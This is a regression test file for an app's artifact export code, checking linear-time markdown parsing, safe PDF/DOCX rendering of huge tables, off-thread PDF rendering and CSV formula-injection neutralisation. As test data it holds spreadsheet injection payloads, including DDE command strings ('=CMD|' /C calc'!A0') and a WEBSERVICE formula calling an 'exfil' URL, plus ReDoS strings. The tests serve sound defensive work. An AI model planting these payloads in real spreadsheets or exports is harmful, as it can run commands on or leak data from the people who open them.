/**
 * Regression tests for artifact export markdown parsing and PDF/DOCX rendering:
 *   - NEW-3: linear-time table separator and inline link parsing (no ReDoS)
 *   - NEW-26: wide/huge tables do not trigger call-stack overflow or negative PDF widths
 */
import { inflateSync } from 'node:zlib'
import { describe, expect, it } from 'vitest'
import { buildApp } from '../src/app.js'
import { createTestDb } from './helpers/db.js'
import {
  inlineToPlainText,
  markdownToDocx,
  markdownToPdf,
  parseInline,
  parseMarkdownBlocks,
  sanitizeCsvCell,
  sheetToSafeCsv,
  slidesToPdf,
  wrapLongPdfTokens,
} from '../src/artifact-export.js'
import { renderPdfInWorker } from '../src/pdf-worker.js'
import { HttpError } from '../src/tenancy.js'

function decodePdfHexStrings(streamText: string): string {
  // PDFKit emits standard-font text inside `[<hex> kern <hex> ...] TJ` arrays.
  const lines: string[] = []
  let idx = 0
  while (idx < streamText.length) {
    const start = streamText.indexOf('[', idx)
    if (start === -1) break
    const end = streamText.indexOf('] TJ', start + 1)
    if (end === -1) break
    const inner = streamText.slice(start + 1, end)
    let line = ''
    let pos = 0
    while (pos < inner.length) {
      const open = inner.indexOf('<', pos)
      if (open === -1) break
      const close = inner.indexOf('>', open + 1)
      if (close === -1) break
      const hex = inner.slice(open + 1, close)
      for (let i = 0; i + 1 < hex.length; i += 2) {
        const byte = Number.parseInt(hex.slice(i, i + 2), 16)
        if (byte >= 32 && byte <= 126) line += String.fromCharCode(byte)
      }
      pos = close + 1
    }
    if (line) lines.push(line)
    idx = end + 4
  }
  return lines.join('\n')
}

function extractPdfStreamsText(pdf: Buffer): string {
  const raw = pdf.toString('latin1')
  const chunks: string[] = []
  let idx = 0
  while (idx < raw.length) {
    const startMarker = raw.indexOf('stream', idx)
    if (startMarker === -1) break
    let dataStart = startMarker + 6
    if (raw[dataStart] === '\r' && raw[dataStart + 1] === '\n') dataStart += 2
    else if (raw[dataStart] === '\n') dataStart += 1
    const endMarker = raw.indexOf('endstream', dataStart)
    if (endMarker === -1) break
    const compressed = pdf.subarray(dataStart, endMarker)
    try {
      const inflated = inflateSync(compressed).toString('latin1')
      chunks.push(inflated, decodePdfHexStrings(inflated))
    } catch {
      const plain = compressed.toString('latin1')
      chunks.push(plain, decodePdfHexStrings(plain))
    }
    idx = endMarker + 9
  }
  return chunks.join('\n')
}

describe('artifact-export ReDoS hardening (NEW-3)', () => {
  it('parses pathological table separator lines in linear time (< 100ms)', () => {
    const evilTable = '|a\n' + ' '.repeat(10_000) + 'x'
    const start = performance.now()
    const blocks = parseMarkdownBlocks(evilTable)
    const elapsedMs = performance.now() - start
    expect(elapsedMs).toBeLessThan(100)
    expect(blocks.length).toBeGreaterThan(0)
  })

  it('parses pathological unmatched link brackets and parens in linear time (< 100ms)', () => {
    const evilBrackets = '['.repeat(50_000) + 'a'
    const evilLinkOpens = '[a]('.repeat(25_000) + 'foo bar)'
    const start = performance.now()
    const runs1 = parseInline(evilBrackets)
    const plain1 = inlineToPlainText(evilBrackets)
    const runs2 = parseInline(evilLinkOpens)
    const plain2 = inlineToPlainText(evilLinkOpens)
    const elapsedMs = performance.now() - start

    expect(elapsedMs).toBeLessThan(100)
    expect(plain1).toBe(evilBrackets)
    expect(runs1.map((r) => r.text).join('')).toBe(evilBrackets)
    expect(plain2).toBe(evilLinkOpens)
    expect(runs2.map((r) => r.text).join('')).toBe(evilLinkOpens)
  })

  it('preserves standard inline formatting and links', () => {
    expect(parseInline('Hello **bold** *italic* `code` [Docs](https://example.com)')).toEqual([
      { text: 'Hello ' },
      { text: 'bold', bold: true },
      { text: ' ' },
      { text: 'italic', italic: true },
      { text: ' ' },
      { text: 'code', code: true },
      { text: ' ' },
      { text: 'Docs' },
    ])
    expect(inlineToPlainText('See [Guide](https://example.com) and `cmd` and **strong**')).toBe(
      'See Guide (https://example.com) and cmd and strong',
    )
    expect(inlineToPlainText('[https://example.com](https://example.com)')).toBe('https://example.com')
  })
})

describe('artifact-export PDF & DOCX table safety (NEW-26)', () => {
  it('renders wide (100-column) tables to PDF without negative width errors or throwing', async () => {
    const cols = 100
    const header = '| ' + Array.from({ length: cols }, (_, i) => `C${i}`).join(' | ') + ' |'
    const sep = '| ' + Array.from({ length: cols }, () => '---').join(' | ') + ' |'
    const row = '| ' + Array.from({ length: cols }, (_, i) => `v${i}`).join(' | ') + ' |'
    const md = `${header}\n${sep}\n${row}\n`

    const start = performance.now()
    const pdf = await markdownToPdf(md)
    const elapsedMs = performance.now() - start
    expect(pdf.subarray(0, 5).toString('ascii')).toBe('%PDF-')
    expect(elapsedMs).toBeLessThan(2000)

    const docx = await markdownToDocx(md)
    expect(docx.subarray(0, 2).toString('ascii')).toBe('PK')
  })

  it('handles large row counts without Math.max spread stack overflow', async () => {
    // 2,000 rows would previously risk spread pressure and unbounded PDF pages.
    const lines = ['| A | B |', '| --- | --- |']
    for (let i = 0; i < 2_000; i += 1) {
      lines.push(`| row-${i} | val-${i} |`)
    }
    const md = lines.join('\n')

    const start = performance.now()
    const pdf = await markdownToPdf(md)
    const elapsedMs = performance.now() - start
    expect(pdf.subarray(0, 5).toString('ascii')).toBe('%PDF-')
    expect(elapsedMs).toBeLessThan(3000)
  })
})

describe('artifact-export Rich Office PDF & inline stripping (#683 #6)', () => {
  it('strips rich inline tokens ([color:...], [hl:...], <u>, ==, ~~) cleanly in linear time', () => {
    const sample =
      'Status: [color:green]Healthy[/color], [hl:pink]Priority[/hl], ==Highlight==, <u>Underlined</u>, ~~Removed~~'
    expect(inlineToPlainText(sample)).toBe(
      'Status: Healthy, Priority, Highlight, Underlined, Removed',
    )

    const runs = parseInline('<u>Key</u> and ~~Old~~ and [color:blue]Blue[/color]')
    expect(runs.some((r) => r.text === 'Key' && r.underline === true)).toBe(true)
    expect(runs.some((r) => r.text === 'Old' && r.strike === true)).toBe(true)
    expect(runs.some((r) => r.text === 'Blue')).toBe(true)
    expect(runs.map((r) => r.text).join('')).toBe('Key and Old and Blue')

    // Adversarial unmatched tags stay linear O(N)
    const evil = '<u>'.repeat(10_000) + '[color:blue]'.repeat(10_000) + '[hl:pink]'.repeat(10_000)
    const started = performance.now()
    inlineToPlainText(evil)
    expect(performance.now() - started).toBeLessThan(150)
  })

  it('markdownToPdf strips Rich Document metadata comments and inline formatting tags', async () => {
    const md = [
      '<!-- morehelm-doc-style: {"fontFamily":"serif","fontSizePx":16} -->',
      '<!-- mh-block: {"role":"title","align":"center","color":"blue"} -->',
      '# Quarterly Audit',
      '',
      '<!-- mh-block: {"highlight":"yellow"} -->',
      'Summary with [color:red]urgent[/color], [hl:green]verified[/hl], <u>signed</u>, ==noted==, and ~~draft~~.',
      '',
      '- [x] Completed check',
      '- [ ] Pending review',
    ].join('\n')

    const pdf = await markdownToPdf(md)
    expect(pdf.subarray(0, 5).toString('ascii')).toBe('%PDF-')
    const text = extractPdfStreamsText(pdf)
    expect(text).toContain('Quarterly Audit')
    expect(text).toContain('Completed check')
    expect(text).not.toContain('morehelm-doc-style')
    expect(text).not.toContain('mh-block')
    expect(text).not.toContain('[color:')
    expect(text).not.toContain('[/color]')
    expect(text).not.toContain('[hl:')
    expect(text).not.toContain('<u>')
    expect(text).not.toContain('==noted==')
    expect(text).not.toContain('~~draft~~')
  })

  it('slidesToPdf strips Rich Slide metadata comments, column breaks, and private speaker notes', async () => {
    const deck = [
      '<!-- morehelm-deck: {"theme":"forest","fontFamily":"serif"} -->',
      '<!-- slide-meta: {"layout":"two-column","align":"left"} -->',
      '## Architecture Overview',
      '',
      '- Left pillar with <u>zero trust</u>',
      '<!-- column-break -->',
      '- Right pillar with [color:blue]offline[/color] mode',
      '<!-- speaker-notes: PRIVATE_SECRET_TALKING_POINT_1 -->',
      '---',
      '## Roadmap',
      '',
      '- Ship v0.14',
      '<!-- notes: PRIVATE_SECRET_TALKING_POINT_2 -->',
      'Notes: PRIVATE_SECRET_TALKING_POINT_3',
      '???',
      'PRIVATE_SECRET_TALKING_POINT_4',
    ].join('\n')

    const pdf = await slidesToPdf(deck)
    expect(pdf.subarray(0, 5).toString('ascii')).toBe('%PDF-')
    const text = extractPdfStreamsText(pdf)
    expect(text).toContain('Architecture Overview')
    expect(text).toContain('zero trust')
    expect(text).toContain('Roadmap')
    expect(text).not.toContain('morehelm-deck')
    expect(text).not.toContain('slide-meta')
    expect(text).not.toContain('column-break')
    expect(text).not.toContain('speaker-notes')
    expect(text).not.toContain('PRIVATE_SECRET_TALKING_POINT_1')
    expect(text).not.toContain('PRIVATE_SECRET_TALKING_POINT_2')
    expect(text).not.toContain('PRIVATE_SECRET_TALKING_POINT_3')
    expect(text).not.toContain('PRIVATE_SECRET_TALKING_POINT_4')
    expect(text).not.toContain('<u>')
    expect(text).not.toContain('[color:')
  })
})

describe('artifact-export PDF linear wrapping, non-blocking worker, and CSV safety (#5 & #11)', () => {
  it('renders 200 KB unbroken-string document and slide PDFs in linear time (vs 15s+ O(N^2) hang) (#5)', async () => {
    // Warm up PDFKit font loading once before measuring linear-time performance.
    await markdownToPdf('# Warmup\n\nShort text.')

    // 2500ms budget tolerates loaded 2-vCPU CI runners while still catching 15s+ O(N^2) regressions.
    const linearBudgetMs = 2500

    const hugeUnbrokenDoc = '# Long Token\n\n' + 'a'.repeat(200_000)
    const startDoc = performance.now()
    const docPdf = await markdownToPdf(hugeUnbrokenDoc)
    const docElapsedMs = performance.now() - startDoc
    expect(docPdf.subarray(0, 5).toString('ascii')).toBe('%PDF-')
    expect(docElapsedMs).toBeLessThan(linearBudgetMs)

    const hugeUnbrokenSlide = '# Slide\n\n' + 'b'.repeat(200_000)
    const startSlide = performance.now()
    const slidePdf = await slidesToPdf(hugeUnbrokenSlide)
    const slideElapsedMs = performance.now() - startSlide
    expect(slidePdf.subarray(0, 5).toString('ascii')).toBe('%PDF-')
    expect(slideElapsedMs).toBeLessThan(linearBudgetMs)

    const hugeTable = `| Col |\n| --- |\n| ${'W'.repeat(100_000)} |`
    const startTable = performance.now()
    const tablePdf = await markdownToPdf(hugeTable)
    const tableElapsedMs = performance.now() - startTable
    expect(tablePdf.subarray(0, 5).toString('ascii')).toBe('%PDF-')
    expect(tableElapsedMs).toBeLessThan(linearBudgetMs)
  })

  it('keeps /api/health responsive during PDF export and strips style trailers + neutralizes formula injection in CSV exports (#5 & #11)', async () => {
    const db = await createTestDb()
    const app = await buildApp(db)
    try {
      const reg = await app.inject({
        method: 'POST',
        url: '/api/auth/register',
        payload: { email: 'alice-csv-pdf@example.com', password: 'password12345', name: 'Alice' },
      })
      expect(reg.statusCode).toBe(200)
      const rawCookie = reg.headers['set-cookie']
      const cookie = (Array.isArray(rawCookie) ? rawCookie[0] : rawCookie)?.split(';')[0] ?? ''

      // 1. Safe CSV export: strips <!-- morehelm-sheet-style --> and neutralizes formula injection
      //    while keeping safe allowlisted formulas and plain signed numbers.
      const styledDangerousSheet = [
        'Label,Value,Formula,Danger',
        'Total,-42.5,=SUM(B2:B2),"=WEBSERVICE(""https://example.com/exfil"")"',
        'Calc,+10,=AVERAGE(B2:B3),=CMD|\' /C calc\'!A0',
        'Plus,1,+cmd|\' /C calc\'!A0,-2+3+cmd|\' /C calc\'!A0',
        'At,2,@SUM(1+1)*cmd|\' /C calc\'!A0,"\t=1+1"',
        'Cr,3,"\r=1+1","  =HYPERLINK(""https://example.com"")"',
        '<!-- morehelm-sheet-style: {"v":1,"sheets":{"0":{"freezeHeader":true}}} -->',
      ].join('\n')

      const sheetRes = await app.inject({
        method: 'POST',
        url: '/api/artifacts',
        headers: { cookie },
        payload: { kind: 'sheet', title: 'CSV Safety', content: styledDangerousSheet },
      })
      expect(sheetRes.statusCode).toBe(200)
      const sheetId = (sheetRes.json() as { id: string }).id

      for (const fmt of ['csv', 'source'] as const) {
        const csvRes = await app.inject({
          method: 'GET',
          url: `/api/artifacts/${sheetId}/export?format=${fmt}`,
          headers: { cookie },
        })
        expect(csvRes.statusCode).toBe(200)
        expect(csvRes.headers['content-type']).toContain('text/csv')
        expect(csvRes.body).not.toContain('morehelm-sheet-style')
        // Safe allowlisted formulas and plain signed numbers remain usable
        expect(csvRes.body).toContain(',-42.5,=SUM(B2:B2),')
        expect(csvRes.body).toContain(',+10,=AVERAGE(B2:B3),')
        // Dangerous formulas & CSV injection vectors are neutralized with a leading apostrophe
        expect(csvRes.body).toContain(`"'=WEBSERVICE(""https://example.com/exfil"")"`)
        expect(csvRes.body).toContain(`'=CMD|' /C calc'!A0`)
        expect(csvRes.body).toContain(`'+cmd|' /C calc'!A0`)
        expect(csvRes.body).toContain(`'-2+3+cmd|' /C calc'!A0`)
        expect(csvRes.body).toContain(`'@SUM(1+1)*cmd|' /C calc'!A0`)
        expect(csvRes.body).toContain(`'\t=1+1`)
        expect(csvRes.body).toContain(`'\r=1+1`)
        expect(csvRes.body).toContain(`"'  =HYPERLINK(""https://example.com"")"`)
      }

      // 2. PDF export runs off the main event loop so /api/health stays responsive.
      const bigDocRes = await app.inject({
        method: 'POST',
        url: '/api/artifacts',
        headers: { cookie },
        payload: {
          kind: 'document',
          title: 'Big PDF',
          content: '# Large Report\n\n' + 'x'.repeat(200_000),
        },
      })
      expect(bigDocRes.statusCode).toBe(200)
      const bigDocId = (bigDocRes.json() as { id: string }).id

      const pdfPromise = app.inject({
        method: 'GET',
        url: `/api/artifacts/${bigDocId}/export?format=pdf`,
        headers: { cookie },
      })
      const healthStart = performance.now()
      const healthRes = await app.inject({ method: 'GET', url: '/api/health' })
      const healthElapsedMs = performance.now() - healthStart

      const pdfRes = await pdfPromise
      expect(healthRes.statusCode).toBe(200)
      expect(healthElapsedMs).toBeLessThan(200)
      expect(pdfRes.statusCode).toBe(200)
      expect(pdfRes.rawPayload.subarray(0, 5).toString('ascii')).toBe('%PDF-')
    } finally {
      await app.close()
      await db.close()
    }
  })

  it('renderPdfInWorker renders cleanly in worker_threads and terminates cleanly with 504 on timeout (#5)', async () => {
    const okPdf = await renderPdfInWorker('document', '# Worker PDF\n\nRendered off-thread.')
    expect(okPdf.subarray(0, 5).toString('ascii')).toBe('%PDF-')
    expect(extractPdfStreamsText(okPdf)).toContain('Worker PDF')

    // Force an immediate hard timeout (1ms) and verify clean 504 rejection without hanging
    let caught: unknown
    try {
      await renderPdfInWorker('document', '# Slow\n\n' + 'a'.repeat(50_000), { timeoutMs: 1 })
    } catch (err) {
      caught = err
    }
    expect(caught).toBeInstanceOf(HttpError)
    expect((caught as HttpError).statusCode).toBe(504)
  })

  it('wrapLongPdfTokens and sheetToSafeCsv handle surrogate pairs, multi-sheet trailers, and formula vectors cleanly (#5 & #11)', () => {
    const emojiStr = '🚀'.repeat(40)
    const wrapped = wrapLongPdfTokens(emojiStr, 15)
    expect(wrapped).toContain('\n')
    expect(wrapped.replace(/\n/g, '')).toBe(emojiStr)
    expect(wrapLongPdfTokens('Normal prose words stay intact.', 64)).toBe('Normal prose words stay intact.')

    expect(sanitizeCsvCell('=SUM(A1:A5)')).toBe('=SUM(A1:A5)')
    expect(sanitizeCsvCell('-42.5')).toBe('-42.5')
    expect(sanitizeCsvCell('=WEBSERVICE("https://example.com")')).toBe(`'=WEBSERVICE("https://example.com")`)
    expect(sanitizeCsvCell("=CMD|' /C calc'!A0")).toBe(`'=CMD|' /C calc'!A0`)
    expect(sanitizeCsvCell('+1+1')).toBe("'+1+1")
    expect(sanitizeCsvCell('-1+1')).toBe("'-1+1")
    expect(sanitizeCsvCell('@SUM(A1:A2)')).toBe("'@SUM(A1:A2)")
    expect(sanitizeCsvCell('\t=1+1')).toBe("'\t=1+1")
    expect(sanitizeCsvCell('\r=1+1')).toBe("'\r=1+1")

    const multi = [
      '--- sheet: Q1 ---',
      'Name,Formula',
      'Safe,=SUM(A1:A2)',
      'Evil,=WEBSERVICE("https://example.com")',
      '--- sheet: Q2 ---',
      'Name,Delta',
      'Neg,-12.5',
      'Inject,@SUM(1+1)',
      '<!-- morehelm-sheet-style: {"v":1,"sheets":{"0":{"freezeHeader":true}}} -->',
    ].join('\n')
    const safeMulti = sheetToSafeCsv(multi)
    expect(safeMulti).not.toContain('morehelm-sheet-style')
    expect(safeMulti).toContain('Safe,=SUM(A1:A2)')
    expect(safeMulti).toContain(`"'=WEBSERVICE(""https://example.com"")"`)
    expect(safeMulti).toContain('Neg,-12.5')
    expect(safeMulti).toContain("Inject,'@SUM(1+1)")
  })
})
